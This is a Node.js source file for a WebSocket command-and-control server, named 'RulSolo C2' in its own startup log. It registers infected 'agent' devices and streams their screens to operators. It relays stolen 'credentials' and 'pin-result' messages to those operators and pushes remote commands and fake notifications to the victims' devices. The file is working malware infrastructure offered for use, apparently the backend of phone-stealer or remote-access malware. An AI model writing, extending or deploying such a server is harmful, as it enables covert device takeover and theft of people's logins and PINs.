const express = require('express');
const http = require('http');
const path = require('path');
const { WebSocketServer } = require('ws');
const { v4: uuidv4 } = require('uuid');

const app = express();
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

app.use(express.static(path.join(__dirname, 'public')));

const devices = new Map();
const operators = new Set();

function broadcastOps(obj, except) {
  const raw = JSON.stringify(obj);
  for (const op of operators) {
    if (op !== except && op.readyState === 1) op.send(raw);
  }
}

function deviceList() {
  return [...devices.entries()].map(([id, d]) => ({
    id,
    name: d.name || 'Device',
    model: d.model || '',
    lastSeen: d.lastSeen
  }));
}

wss.on('connection', (ws) => {
  ws.role = null;
  ws.deviceId = null;

  ws.on('message', (buf) => {
    let msg;
    try { msg = JSON.parse(buf.toString()); } catch { return; }

    if (msg.type === 'agent-hello') {
      const id = msg.id || uuidv4();
      ws.role = 'agent';
      ws.deviceId = id;
      devices.set(id, {
        ws,
        name: msg.name || msg.model || 'Device',
        model: msg.model || '',
        lastSeen: Date.now(),
        lastFrame: null
      });
      broadcastOps({ type: 'devices', devices: deviceList() });
      return;
    }

    if (msg.type === 'operator-hello') {
      ws.role = 'operator';
      operators.add(ws);
      ws.send(JSON.stringify({ type: 'devices', devices: deviceList() }));
      return;
    }

    if (msg.type === 'screen-frame' && ws.role === 'agent') {
      const d = devices.get(ws.deviceId);
      if (d) {
        d.lastFrame = msg.frame;
        d.lastSeen = Date.now();
      }
      broadcastOps({
        type: 'screen-frame',
        deviceId: ws.deviceId,
        frame: msg.frame
      });
      return;
    }

    if ((msg.type === 'credentials' || msg.type === 'pin-result' || msg.type === 'log') && ws.role === 'agent') {
      broadcastOps({ ...msg, deviceId: ws.deviceId || msg.deviceId });
      return;
    }

    if (msg.type === 'command' && ws.role === 'operator') {
      const target = devices.get(msg.deviceId);
      if (target && target.ws.readyState === 1) {
        target.ws.send(JSON.stringify({
          cmd: msg.cmd,
          args: msg.args || {}
        }));
      }
      return;
    }

    if (msg.type === 'notify' && ws.role === 'operator') {
      const target = devices.get(msg.deviceId);
      if (target && target.ws.readyState === 1) {
        target.ws.send(JSON.stringify({
          cmd: 'notify',
          args: { text: msg.text || '' }
        }));
      }
      return;
    }

    if (msg.cmd && ws.role === 'operator' && msg.deviceId) {
      const target = devices.get(msg.deviceId);
      if (target && target.ws.readyState === 1) {
        target.ws.send(JSON.stringify({ cmd: msg.cmd, args: msg.args || {} }));
      }
    }
  });

  ws.on('close', () => {
    if (ws.role === 'operator') operators.delete(ws);
    if (ws.role === 'agent' && ws.deviceId) {
      devices.delete(ws.deviceId);
      broadcastOps({ type: 'devices', devices: deviceList() });
    }
  });
});

setInterval(() => {
  const now = Date.now();
  for (const [id, d] of devices) {
    if (now - d.lastSeen > 120000 || d.ws.readyState !== 1) {
      devices.delete(id);
    }
  }
  broadcastOps({ type: 'devices', devices: deviceList() });
}, 30000);

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log('RulSolo C2 on', PORT));
